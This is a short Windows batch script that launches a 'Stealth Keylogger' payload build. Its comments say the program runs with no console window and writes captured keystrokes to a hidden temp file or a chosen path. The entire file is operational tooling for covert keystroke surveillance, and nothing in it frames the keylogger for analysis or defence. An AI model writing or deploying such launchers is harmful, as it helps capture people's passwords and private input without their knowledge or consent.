@echo off
rem Launches the release Stealth Keylogger (payload build; no console window needed).
rem Log sink: %TEMP%\xxxxxxxx.tmp unless keylogger was started with -tag <path>.
start "" "%~dp0stealthkeylogger\payload\keylogger.exe"
